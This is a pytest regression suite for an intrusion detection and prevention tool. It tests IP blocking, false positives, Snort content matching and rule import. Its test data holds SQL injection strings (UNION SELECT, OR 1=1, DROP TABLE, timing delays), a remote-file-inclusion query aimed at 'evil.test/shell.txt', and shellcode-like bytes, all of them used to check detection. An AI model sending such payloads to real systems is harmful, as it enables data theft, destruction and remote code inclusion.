"""
Regression tests: shipped configuration, IPS block direction, false positives, Snort import.
"""

import argparse
import random
import time

import pytest
import yaml
from scapy.all import ICMP, IP, TCP, Raw

from sentinelpy import cli
from sentinelpy.core.packet_record import normalize_packet
from sentinelpy.detection.signature_engine import SignatureEngine, match_contents
from sentinelpy.enrichment.ip_reputation import IPReputationChecker
from sentinelpy.ips import blocker as blocker_module
from sentinelpy.ips.blocker import IPSBlocker
from sentinelpy.rules.models import ContentPattern, SignatureRule
from sentinelpy.rules.snort_importer import convert_rule, import_rules_file
from sentinelpy.storage.database import DatabaseStorage

ME, REMOTE = "192.168.1.10", "93.184.216.34"


def outgoing(data=b"", dport=80, sport=50000, flags="PA", src=ME):
    pkt = IP(src=src, dst=REMOTE) / TCP(sport=sport, dport=dport, flags=flags)
    return pkt / Raw(data) if data else pkt


def incoming(data=b"", sport=80, dport=50000, flags="PA"):
    pkt = IP(src=REMOTE, dst=ME) / TCP(sport=sport, dport=dport, flags=flags)
    return pkt / Raw(data) if data else pkt


def http_get(query, src=ME):
    return outgoing(b"GET /item.php?" + query + b" HTTP/1.1\r\nHost: shop.test\r\n\r\n", src=src)


@pytest.fixture
def ips(tmp_path):
    return IPSBlocker(db_path=str(tmp_path / "ips.db"), dry_run=True, never_block=[ME, "10.9.0.0/16"])


def blocked(ips):
    return {b["ip"] for b in ips.list_blocks()}


# --- Shipped configuration -------------------------------------------------

@pytest.fixture
def shipped_config(tmp_path):
    """The committed config, with only the output paths redirected for the test."""
    with open("config/ids.yaml", encoding="utf-8") as f:
        config = yaml.safe_load(f)
    config["storage"] = {
        "database_path": str(tmp_path / "s.db"),
        "jsonl_path": str(tmp_path / "s.jsonl"),
        "text_log_path": str(tmp_path / "s.log"),
    }
    path = tmp_path / "ids.yaml"
    path.write_text(yaml.safe_dump(config), encoding="utf-8")
    return str(path)


def test_replay_works_with_shipped_config(shipped_config, tmp_path):
    cli.cmd_replay(argparse.Namespace(
        config=shipped_config, pcap="tests/pcaps/tcp_port_scan.pcap", max_packets=None
    ))
    alerts = DatabaseStorage(str(tmp_path / "s.db")).get_recent_alerts()
    assert "SPY-B1001" in {a["rule_id"] for a in alerts}


def test_run_works_with_shipped_config(shipped_config, monkeypatch):
    seen = []
    monkeypatch.setattr(cli.LiveCapture, "start", lambda self, handler: seen.append(handler))
    cli.cmd_run(argparse.Namespace(config=shipped_config, interface=None))
    assert seen


def test_config_sections_without_values_are_ignored(tmp_path):
    path = tmp_path / "c.yaml"
    path.write_text("tuning:\n  # nothing here\nsensor_id: x\n", encoding="utf-8")
    assert cli.load_config(str(path)) == {"sensor_id": "x"}


# --- IPS -------------------------------------------------------------------

def test_known_bad_destination_is_blocked_instead_of_local_host(replay, ips):
    reputation = IPReputationChecker()
    reputation.add_ip(REMOTE)
    replay([outgoing(dport=443, flags="S")], ip_reputation=reputation, ips_blocker=ips)
    assert blocked(ips) == {REMOTE}


def test_attacker_is_blocked_but_protected_sender_is_not(replay, ips):
    attack = b"id=1%20UNION%20SELECT%20password"
    assert "SPY-1007" in replay([http_get(attack)], ips_blocker=ips)
    assert blocked(ips) == set()
    replay([http_get(attack, src="203.0.113.7")], ips_blocker=ips)
    assert blocked(ips) == {"203.0.113.7"}


def test_leaked_password_does_not_block_its_owner(replay, ips):
    packet = outgoing(b"POST /login HTTP/1.1\r\n\r\nuser=a&pass=b", src="203.0.113.7")
    assert "SPY-1003" in replay([packet], ips_blocker=ips)
    assert blocked(ips) == set()


@pytest.mark.parametrize("ip", [
    ME, "10.9.1.2", "127.0.0.1", "::1", "0.0.0.0", "224.0.0.1", "255.255.255.255", "fe80::1", "bad", "",
])
def test_protected_addresses_are_never_blocked(ips, ip):
    assert not ips.block(ip)
    assert blocked(ips) == set()


def test_dry_run_blocks_become_real_when_dry_run_is_turned_off(tmp_path, monkeypatch):
    added, removed = [], []
    monkeypatch.setattr(blocker_module, "_firewall_add", lambda ip: added.append(ip) or True)
    monkeypatch.setattr(blocker_module, "_firewall_remove", lambda ip: removed.append(ip) or True)
    path = str(tmp_path / "ips.db")

    simulated = IPSBlocker(db_path=path, dry_run=True)
    assert simulated.block(REMOTE) and added == []

    live = IPSBlocker(db_path=path, dry_run=False)
    assert live.block(REMOTE) and added == [REMOTE]
    # A real block is lifted for real even if dry_run is on again by then
    assert IPSBlocker(db_path=path, dry_run=True).unblock(REMOTE) and removed == [REMOTE]


def test_block_stays_listed_when_firewall_refuses_to_remove_it(tmp_path, monkeypatch):
    monkeypatch.setattr(blocker_module, "_firewall_add", lambda ip: True)
    monkeypatch.setattr(blocker_module, "_firewall_remove", lambda ip: False)
    live = IPSBlocker(db_path=str(tmp_path / "ips.db"))
    live.block(REMOTE)
    assert not live.unblock(REMOTE)
    assert blocked(live) == {REMOTE}


@pytest.mark.parametrize("admin, dry_run, works", [(True, False, True), (False, False, False), (False, True, True)])
def test_missing_rights_are_reported_once_at_the_start(tmp_path, monkeypatch, caplog, admin, dry_run, works):
    added = []
    monkeypatch.setattr(blocker_module, "_may_change_firewall", lambda: admin)
    monkeypatch.setattr(blocker_module, "_firewall_add", lambda ip: added.append(ip) or True)
    blocker = IPSBlocker(db_path=str(tmp_path / "ips.db"), dry_run=dry_run)
    blocker.start()
    assert blocker.block(REMOTE) is blocker.should_block("critical") is works
    blocker.stop()
    assert added == ([REMOTE] if works and not dry_run else [])
    assert ("Automatic blocking is OFF" in caplog.text) is not works


# --- False positives and missed attacks --------------------------------------

def test_server_replies_are_not_a_port_scan(replay):
    assert "SPY-B1001" not in replay(
        [incoming(sport=443, dport=50000 + i, flags="SA") for i in range(40)]
    )


@pytest.mark.parametrize("flags", ["S", "", "F", "FPU"])
def test_port_scan_variants_are_detected(replay, flags):
    assert "SPY-B1001" in replay([outgoing(dport=p, flags=flags) for p in range(1000, 1020)])


def test_ping_sweep_needs_many_hosts(replay):
    def ping(host):
        return IP(src=ME, dst=f"192.168.1.{host}") / ICMP(type=8)
    assert "SPY-B1002" not in replay([ping(1) for _ in range(30)])
    assert "SPY-B1002" in replay([ping(h) for h in range(20, 32)])


@pytest.mark.parametrize("query", [
    b"id=1 union select 1,2",
    b"id=1%20UNION%20ALL%20SELECT%20a",
    b"id=1+union+select+a",
    b"id=1%2520union%2520select%2520a",
    b"id=1/**/union/**/select/**/a",
    b"id=1%27%20or%201=1",
    b"id=1'or'1'='1",
    b"user=admin'--%20",
    b"id=1;DROP%20TABLE%20users",
    b"id=1%20AND%20SLEEP(5)",
    b"id=1'%3BWAITFOR%20DELAY%20'0:0:5'",
    b"id=(select%20name%20from%20information_schema.tables)",
])
def test_sql_injection_is_detected(replay, query):
    assert "SPY-1007" in replay([http_get(query)])


def test_sql_injection_rule_cannot_be_stalled_by_crafted_input(replay):
    start = time.perf_counter()
    replay([http_get(b"id=1 union" + b"/**/" * 300 + b"x")])
    assert time.perf_counter() - start < 2


@pytest.mark.parametrize("body", [
    b"------WebKitFormBoundaryAbC\r\nContent-Disposition: form-data; name=\"f\"\r\n\r\n"
    b"holiday photo\r\n------WebKitFormBoundaryAbC--\r\n",
    b"comment=please+select+a+gift+from+our+shop+or+call+us",
    b"note=the+student+union+selected+a+president",
    b"code=time.sleep(5)",
])
def test_normal_form_posts_raise_no_web_attack_alert(replay, body):
    alerts = replay([outgoing(b"POST /form HTTP/1.1\r\nHost: shop.test\r\n\r\n" + body), outgoing(body)])
    assert alerts == set()


def test_normal_browsing_raises_no_alert(replay):
    assert replay([outgoing(
        b"GET /index.php?page=2 HTTP/1.1\r\nHost: shop.test\r\n"
        b"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n"
        b"Referer: http://shop.test/list.php?page=1\r\n\r\n"
    )]) == set()


def test_random_download_data_is_not_an_executable(replay):
    rng = random.Random(1)
    assert "SPY-1006" not in replay([incoming(rng.randbytes(1400)) for _ in range(1000)])


@pytest.mark.parametrize("payload", [
    b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n\r\nMZ\x90\x00",
    b"MZ\x90\x00" + bytes(74) + b"This program cannot be run in DOS mode",
])
def test_executable_download_is_detected(replay, payload):
    assert "SPY-1006" in replay([incoming(payload)])


# --- Snort content semantics ---------------------------------------------------

@pytest.mark.parametrize("patterns, payload, expected", [
    ([dict(pattern="A"), dict(pattern="B")], b"xBxA", True),               # any order
    ([dict(pattern="A"), dict(pattern="B", distance=0)], b"xBxA", False),  # B must follow A
    ([dict(pattern="A"), dict(pattern="B")], b"A", False),                 # both required
    ([dict(pattern="ab", nocase=True)], b"xAB", True),
    ([dict(pattern="ab")], b"xAB", False),
    ([dict(pattern="|90 ff|x")], b"\x90\xffx", True),
    ([dict(pattern="A", depth=1)], b"xA", False),
    ([dict(pattern="A", offset=1, depth=1)], b"xA", True),
    ([dict(pattern="A"), dict(pattern="B", within=1)], b"AxAB", True),     # second A is the one
    ([dict(pattern="A"), dict(pattern="B", within=1)], b"AxB", False),
    ([dict(pattern="A"), dict(pattern="B", negated=True)], b"AxB", False),
    ([dict(pattern="A"), dict(pattern="B", negated=True)], b"Ax", True),
    ([dict(pattern="A", min_bytes_after=3)], b"Axx", False),
    ([dict(pattern="A", min_bytes_after=3)], b"Axxx", True),
])
def test_content_matching(patterns, payload, expected):
    assert match_contents([ContentPattern(**p) for p in patterns], payload) is expected


# --- Snort importer --------------------------------------------------------------

def snort(options, header="alert tcp any any -> any 80"):
    return convert_rule(f'{header} ( msg:"t"; {options} sid:1; )')


def test_import_keeps_all_contents_with_snort2_and_snort3_modifiers():
    expected = [
        {"pattern": "USER", "nocase": True},
        {"pattern": 'a;b"c|0D|', "distance": 1, "within": 9},
    ]
    snort3, _ = snort(r'content:"USER",nocase; content:"a\;b\"c|0D|",distance 1,within 9;')
    snort2, _ = snort(r'content:"USER"; nocase; content:"a\;b\"c|0D|"; distance:1; within 9;')
    assert snort3["match"]["contents"] == snort2["match"]["contents"] == expected


def test_import_negated_content_is_not_inverted():
    rule, _ = snort('content:"A"; content:!"B";')
    assert rule["match"]["contents"][1] == {"pattern": "B", "negated": True}


@pytest.mark.parametrize("option", ["byte_test:4,>,1,0;", "dsize:>100;", 'pcre:!"/x/";', "flowbits:isnotset,a;"])
def test_import_disables_rules_with_unsupported_conditions(option):
    rule, _ = snort(f'content:"A"; {option}')
    assert rule["enabled"] is False
    assert "unsupported condition" in rule["description"]


@pytest.mark.parametrize("header, options", [
    ("alert tcp any any -> any !80", 'content:"A";'),
    ("alert tcp any any <> any 80", 'content:"A";'),
    ("alert http any any -> any any", 'content:"A";'),
    ("alert tcp [1.1.1.1,2.2.2.2] any -> any 80", 'content:"A";'),
    ("alert tcp any any -> any 80", 'pcre:"/(unclosed/";'),
    ("alert tcp any any -> any 80", 'content:"|9|";'),
])
def test_import_skips_rules_it_would_change(header, options):
    rule, reason = snort(options, header)
    assert rule is None and reason


def test_import_ports_and_attacker():
    rule, _ = snort('content:"A";', "alert tcp $HOME_NET 30100:30102 -> $EXTERNAL_NET 1024:")
    assert rule["match"]["source_ports"] == [30100, 30101, 30102]
    assert rule["match"]["destination_port_range"] == [1024, 65535]
    assert rule["attacker"] == "destination"

    engine, parsed = SignatureEngine(), SignatureRule(**rule)
    assert engine.matches(parsed, normalize_packet(incoming(b"A", sport=30101, dport=2000)))
    assert not engine.matches(parsed, normalize_packet(incoming(b"A", sport=30101, dport=80)))
    assert not engine.matches(parsed, normalize_packet(incoming(b"A", sport=2000, dport=30101)))


def test_detection_filter_alerts_only_above_the_rate():
    rule, _ = snort('content:"A"; detection_filter:track by_src,count 2,seconds 10;')
    engine, parsed = SignatureEngine(), SignatureRule(**rule)

    def at(second, sport=None):
        packet = outgoing(b"A", sport=sport or second)
        packet.time = second
        return engine.triggers(parsed, normalize_packet(packet))

    assert [at(t) for t in (100, 101, 102, 150)] == [False, False, True, False]
    # The same packet sent again is not another match
    assert [at(t, sport=9) for t in (200, 201, 202, 203)] == [False] * 4


def ssh_logins(count, resent, payload=b"", flags="S", new_port=True):
    """Connection attempts to port 22 a second apart, each packet sent `resent` more times."""
    packets = []
    for n in range(count):
        for again in range(resent + 1):
            packet = IP(src=REMOTE, dst=ME) / TCP(sport=40000 + n * new_port, dport=22, seq=1000 + n, flags=flags)
            packet = packet / Raw(payload) if payload else packet
            packet.time = 1000 + n + again / 10
            packets.append(packet)
    return packets


@pytest.mark.parametrize("rule_id, enough, options", [
    ("SPY-B1004", 3, {}),
    ("SNT-19559", 6, {"payload": b"SSH-2.0-client\r\n", "flags": "PA"}),
])
def test_ssh_logins_are_counted_once_each(replay, rule_id, enough, options):
    # Windows sends an unanswered or refused connection request up to four more times
    assert rule_id not in replay(ssh_logins(1, resent=9, **options))
    assert rule_id not in replay(ssh_logins(enough - 1, resent=4, **options))
    assert rule_id in replay(ssh_logins(enough, resent=0, **options))
    assert rule_id in replay(ssh_logins(enough, resent=4, **options))
    # Tools that always use the same source port are still caught
    assert rule_id in replay(ssh_logins(enough, resent=0, new_port=False, **options))


def test_committed_snort_rules_match_their_source():
    with open("rules/signatures/snort_community.yaml", encoding="utf-8") as f:
        committed = yaml.safe_load(f)["rules"]
    result = import_rules_file("rules/snort_community_sample.rules")
    assert result.skipped == [] and result.warnings == []
    assert committed == result.converted


@pytest.mark.parametrize("rule_id, packet", [
    ("SNT-648", outgoing(b"\x90" * 20)),
    ("SNT-144", outgoing(b"user  w0rm\r\n", dport=21)),
    ("SNT-17329", http_get(b"page=http://evil.test/shell.txt")),
    ("SNT-19439", http_get(b"id=1+UNION+SELECT+a+FROM+users")),
    ("SNT-105", incoming(b"2\x00\x00\x00\x06\x00\x00\x00Drives$\x00", sport=2589)),
])
def test_imported_rules_detect_their_attack(replay, rule_id, packet):
    assert rule_id in replay([packet])
